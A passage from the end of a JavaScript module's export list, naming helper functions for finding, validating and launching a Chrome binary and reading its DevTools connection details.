  findChromeBinary,
  resolveChromeBinary,
  validateExecutableFile,
  isHostedCiEnv,
  getPlatformChromeCandidates,
  buildChromeArgs,
  extractDevToolsWsUrlFromStderr,
  readDevToolsActivePort,
  sanitizeDiagnosticText,
  parseChromeStartupTimeoutMs,
  DEFAULT_CHROME_STARTUP_TIMEOUT_MS
};
